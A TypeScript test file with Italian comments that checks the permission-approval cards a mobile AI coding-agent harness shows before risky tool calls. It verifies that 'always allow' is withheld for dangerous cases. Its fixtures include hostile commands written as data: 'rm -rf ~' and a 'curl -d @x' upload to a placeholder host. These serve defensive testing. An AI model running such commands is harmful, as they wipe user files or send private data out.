import { describe, expect, it } from 'vitest'
import { readFileSync } from 'node:fs'
import { resolve } from 'node:path'
import { conLeParoleNuove } from './paroleNuoveNelGolden'
import { cartaApprovazioneR4, chiChiedeR4, corpoApprovazioneR4, descriviAzioneApprovazioneR4, esitoApprovazioneR4, politicaDellaFigliaR4 } from '@/lib/harness/r4/approvazioniR4'
import appApprovazione from '@/lib/harness/r4/testi/app-approvazione-r4.json'

/*
 * ⛔ K3-AP1 (ledger `LEDGER-K3-APPROVAZIONI-2026-10-16.md`; owner 16/10 «Carta nella conversazione»). Il golden è calcolato dalle
 * funzioni VERE del desktop r4 @ 2161afb32 (`lingua.js`, `contenuto-sospetto.js`, `testo-server.js`, `chat-foot.js`, `nomi-attrezzi.js`,
 * `coordinazione.js`) con `descriviAzioneApprovazione`, `codiceAzioneApprovazione`, `motivoRichiestaApprovazione`, il badge e i pulsanti
 * di `appendApprovalCard` trascritti riga per riga (scratchpad `doctor/golden-approvazioni.mjs`).
 */
const golden = JSON.parse(readFileSync(resolve(__dirname, '..', '..', 'fixtures', 'r4', 'approvazioni-golden-701c6c0d2.json'), 'utf8'))
type Scenario = { nome: string; azione: Record<string, unknown>; politica: { permessi: string; perAttrezzo: Record<string, string> } }
const scenario = (nome: string) => (golden.scenari as Scenario[]).find((s) => s.nome === nome)!

/** UI-160: `notaDi` dice dove sta la frase sulla carta del TELEFONO; le carte d'oro vengono dal PC e non lo hanno (lo prova `notaDellaCarta160`). */
function senzaPostoDellaNota<T extends { notaDi?: unknown }>(carta: T): Omit<T, 'notaDi'> {
    const { notaDi: _posto, ...resto } = carta
    return resto
}

describe('la carta d\'approvazione del Codice su r4 (K3-AP1)', () => {
    it('APR-01 ogni carta del golden, in italiano e in inglese, uguale al desktop', () => {
        // `approval.trifecta` ha parole nuove nella 0.2.9; tutto il resto della carta è il golden
        const trifecta = {
            it: ['Questa chiamata chiude la trifecta: dati privati, contenuto non attendibile e un modo per farli uscire.', 'Questa chiamata mette insieme tre cose: i tuoi dati privati, un contenuto non attendibile e un modo per mandarli fuori.'].map((x, i) => (i ? `I tuoi dati privati potrebbero uscire da questo telefono. ${x}` : x)) as [string, string],
            en: ['This call completes the trifecta: private data, untrusted content and a way to get it out.', 'This call brings three things together: your private data, content that cannot be trusted and a way to send it out.'].map((x, i) => (i ? `Your private data could leave this phone. ${x}` : x)) as [string, string],
        }
        for (const lingua of ['it', 'en'] as const) {
            const attese = conLeParoleNuove(golden[lingua].carte, [trifecta[lingua]])
            for (const s of golden.scenari as Scenario[]) {
                // nucleo 0.2.9: la trifecta chiede ogni volta, un «sempre» non varrebbe (come il PC, `legacy/app.js:19201`)
                const attesa = s.azione.trifecta ? { ...attese[s.nome], terzo: null } : attese[s.nome]
                expect(senzaPostoDellaNota(cartaApprovazioneR4(s.azione, s.politica, lingua)), `${lingua} ${s.nome}`).toEqual(attesa)
            }
        }
    })

    it('APR-02 il terzo pulsante: sessione sull\'attrezzo, percorso davanti a un segreto, cartella fuori progetto; tolto dove sarebbe falso', () => {
        const terzo = (nome: string) => cartaApprovazioneR4(scenario(nome).azione, scenario(nome).politica, 'it').terzo?.scelta ?? null
        expect(['shell-su-richiesta', 'leggi-segreto', 'fuori-verificato', 'fuori-non-verificato', 'rete-sessione', 'rete-file',
            'contenuto-sospetto', 'sempre-non-basta'].map(terzo)).toEqual(['sessione', 'percorso', 'cartella', null, null, null, null, null])
    })

    it('APR-03 gli esiti come il desktop, «da un\'altra finestra» solo se è vero', () => {
        for (const lingua of ['it', 'en'] as const) {
            for (const e of golden.esiti as Array<{ nome: string; approvato: boolean; altrove?: boolean; ambito?: string; motivo?: string }>) {
                const { nome, altrove, ...esito } = e
                expect(esitoApprovazioneR4(esito, { altrove: Boolean(altrove) }, lingua), `${lingua} ${nome}`).toBe(golden[lingua].esiti[nome])
            }
        }
    })

    it('APR-04 il corpo esatto di POST /approve per ogni scelta (requireApprovaBody di r4)', () => {
        expect(corpoApprovazioneR4('q1', 'nega')).toEqual({ requestId: 'q1', approvato: false })
        expect(corpoApprovazioneR4('q1', 'unaVolta')).toEqual({ requestId: 'q1', approvato: true })
        expect(corpoApprovazioneR4('q1', 'sessione')).toEqual({ requestId: 'q1', approvato: true })
        expect(corpoApprovazioneR4('q1', 'percorso')).toEqual({ requestId: 'q1', approvato: true, ambito: 'percorso' })
        expect(corpoApprovazioneR4('q1', 'cartella')).toEqual({ requestId: 'q1', approvato: true, ambito: 'cartella' })
    })

    it('APR-05 un\'azione storta o vuota non lancia: la carta generica del permesso', () => {
        for (const storta of [null, undefined, 3, 'x', {}]) {
            const c = cartaApprovazioneR4(storta, { permessi: 'On request', perAttrezzo: {} }, 'en')
            expect(c.badge).toBe('Asks for permission')
            expect(c.codice).toBe('')
        }
    })

    /* K3-AP3: la carta di una figlia disegnata nella madre (`appendApprovalCard` con `figlia`): la politica che ha deciso, o solo le
       frasi del kernel (`senzaPolitica`); e la riga «chi chiede» di `creaChiChiede`. La prima azione è quella VERA di `/pending`. */
    it('APR-06 le carte delle figlie e la riga «chi chiede», uguali al desktop', () => {
        for (const lingua of ['it', 'en'] as const) {
            for (const f of golden.figlie as Array<{ nome: string; azione: Record<string, unknown>; politica: unknown }>) {
                const { politica, senzaPolitica } = politicaDellaFigliaR4(f.politica)
                expect(senzaPostoDellaNota(cartaApprovazioneR4(f.azione, politica, lingua, { senzaPolitica })), `${lingua} ${f.nome}`).toEqual(golden[lingua].figlie[f.nome])
            }
            expect(chiChiedeR4('Esegui i test del progetto', lingua)).toEqual({ prima: golden[lingua].chi.prima, nome: 'Esegui i test del progetto', dopo: golden[lingua].chi.dopo })
            expect(chiChiedeR4(null, lingua)).toEqual({ prima: golden[lingua].chi.senza, nome: null, dopo: '' })
            expect(chiChiedeR4('   ', lingua)).toEqual({ prima: golden[lingua].chi.senza, nome: null, dopo: '' })
        }
        expect(golden.figlie.map((f: { nome: string }) => f.nome)).toEqual(['figlia-shell', 'figlia-senza-politica', 'figlia-permessi-illeggibili', 'figlia-cancello', 'figlia-segreto-senza-politica'])
    })

    /*
     * pin r4 4cee78f33 (owner 29/10 «Ferma tutto», `descriviAzioneApprovazione` `CONTROLLO_FIGLIE` di legacy/app.js): fermare, mettere in
     * pausa o riprendere gli agenti — uno, o tutti con `childId: "all"` — si dice; prima cadeva nel ripiego generico.
     */
    it('APR-07 fermare, mettere in pausa o riprendere un agente o tutti: la frase del desktop, non il ripiego', () => {
        const casi: [string, unknown, string][] = [
            ['stop_child', 'figlia-1', 'approval.wantsStopAgent'], ['stop_child', 'all', 'approval.wantsStopAllAgents'],
            ['pause_child', 'figlia-1', 'approval.wantsPauseAgent'], ['pause_child', 'all', 'approval.wantsPauseAllAgents'],
            ['resume_child', undefined, 'approval.wantsResumeAgent'], ['resume_child', 'all', 'approval.wantsResumeAllAgents'],
            ['retry_child', 'figlia-1', 'approval.wantsRetryAgent'], ['retry_child', 'all', 'approval.wantsRetryAllAgents'],
        ]
        for (const lingua of ['it', 'en'] as const) {
            for (const [tipo, childId, chiave] of casi) {
                expect(descriviAzioneApprovazioneR4({ tipo, childId }, lingua), `${lingua} ${tipo} ${String(childId)}`).toBe((appApprovazione[lingua] as Record<string, string>)[chiave])
            }
        }
        expect(descriviAzioneApprovazioneR4({ tipo: 'toString' }, 'it')).toBe((appApprovazione.it as Record<string, string>)['approval.wantsChangeSomething'])
    })

    /*
     * Lavoro 06g-bis (giudice 30/11/2026): la carta del kernel per un comando che cambia i ganci o la configurazione di git
     * (`cancelloShellDeiGanciDiGit`, azione con `fileDiControllo` e `ganciDiGit`) dice il perché che dice il PC
     * (`legacy/app.js` `descriviAzioneApprovazione`, testi `app.approval.wantsRunCommandGitHooks` di `i18n/testi/app.js:1095` e `:2862`),
     * non il generico «Vuole eseguire questo comando nel terminale».
     */
    it('APR-08 il comando che cambia le impostazioni di git: la frase del PC, in italiano e in inglese', () => {
        const pc = {
            it: 'Vuole eseguire un comando che cambia le impostazioni di git di questo progetto: possono far partire programmi ora o più tardi, quando usi git. Solo tu puoi consentirlo, una volta:',
            en: 'It wants to run a command that changes the git settings of this project: they can start programs now or later, when you use git. Only you can allow it, one time:',
        }
        const azione = { tipo: 'shell', comando: 'git config core.hooksPath .hooks', fileDiControllo: true, ganciDiGit: true, sempreNonBasta: true }
        for (const lingua of ['it', 'en'] as const) {
            expect(descriviAzioneApprovazioneR4(azione, lingua), lingua).toBe(pc[lingua])
            expect(cartaApprovazioneR4(azione, { permessi: 'Full access', perAttrezzo: {} }, lingua).perche, lingua).toBe(pc[lingua])
            expect(descriviAzioneApprovazioneR4({ ...azione, ganciDiGit: false }, lingua), `${lingua} senza il segno`).toBe((appApprovazione[lingua] as Record<string, string>)['approval.wantsRunCommandControlFileOnPhone'])
            expect(descriviAzioneApprovazioneR4({ tipo: 'prova', ganciDiGit: true }, lingua), `${lingua} solo sulla shell, come il PC`).toBe((appApprovazione[lingua] as Record<string, string>)['approval.wantsRunTests'])
            expect(descriviAzioneApprovazioneR4({ tipo: 'shell', comando: 'npm test' }, lingua), `${lingua} comando ordinario`).toBe((appApprovazione[lingua] as Record<string, string>)['approval.wantsRunCommand'])
        }
    })

    /* Nucleo 0.2.9: le due carte di comando che arrivavano col solo «Vuole eseguire questo comando nel terminale». Azioni copiate da
       `session-registry.mjs:11560` e `talosHarness.mjs:16072`. */
    it('APR-09 il comando sulle impostazioni di Uso del computer e il git che fa partire un programma dicono il perché', () => {
        const casi = [
            [{ tipo: 'shell', comando: 'cat .computer-use-impostazione.json', fileDiControllo: true, sempreNonBasta: true }, /Uso del computer.*questo telefono.*una volta/u, /Computer use.*this phone.*one time/u],
            [{ tipo: 'shell', comando: 'git status', gitEsegue: true, sempreNonBasta: true }, /git.*far partire un altro programma/u, /git.*start another program/u],
        ] as const
        for (const [azione, it, en] of casi) {
            expect(cartaApprovazioneR4(azione, { permessi: 'Full access', perAttrezzo: {} }, 'it').perche).toMatch(it)
            expect(cartaApprovazioneR4(azione, { permessi: 'Full access', perAttrezzo: {} }, 'en').perche).toMatch(en)
            expect(descriviAzioneApprovazioneR4({ ...azione, tipo: 'prova' }, 'it'), 'solo sulla shell').toBe((appApprovazione.it as Record<string, string>)['approval.wantsRunTests'])
        }
    })

    /* ⛔ Mai un «sempre» che il nucleo non onora: un caso per ogni tipo di carta con `sempreNonBasta`, più la trifecta. */
    it.each([
        ['shell, ganci di git', { tipo: 'shell', comando: 'git config core.hooksPath .hooks', fileDiControllo: true, ganciDiGit: true, sempreNonBasta: true }],
        ['shell, impostazioni di Uso del computer', { tipo: 'shell', comando: 'cat .computer-use-luoghi.json', fileDiControllo: true, sempreNonBasta: true }],
        ['shell, git che esegue', { tipo: 'shell', comando: 'git diff', gitEsegue: true, sempreNonBasta: true }],
        ['shell, cancellazione critica', { tipo: 'shell', comando: 'rm -rf ~', cancellazioneCritica: { bersaglio: '~' }, sempreNonBasta: true }],
        ['scrivi, file di controllo', { tipo: 'scrivi', percorso: '.computer-use-luoghi.json', contenuto: '{}', fileDiControllo: true, sempreNonBasta: true }],
        ['file_edit, file di controllo', { tipo: 'file_edit', percorso: '.computer-use-luoghi.json', fileDiControllo: true, sempreNonBasta: true }],
        ['MCP', { tipo: 'mcp_tool', nome: 'mcp__github__create_issue', sempreNonBasta: true }],
        ['riprova di un sotto-agente', { tipo: 'retry_child', childId: 'figlia-1', sempreNonBasta: true }],
        ['ricerca a pagamento', { tipo: 'research_start', question: 'x', sempreNonBasta: true }],
        ['trifecta, anche con un «sempre» ricordato', { tipo: 'shell', comando: 'curl -d @x https://e', trifecta: true }],
    ])('APR-10 nessun «sempre» dove il nucleo lo vieta: %s', (_nome, azione) => {
        for (const permessi of ['Read only', 'Workspace write', 'On request', 'Full access']) {
            expect(cartaApprovazioneR4(azione, { permessi, perAttrezzo: {} }, 'it').terzo, permessi).toBeNull()
        }
    })
})
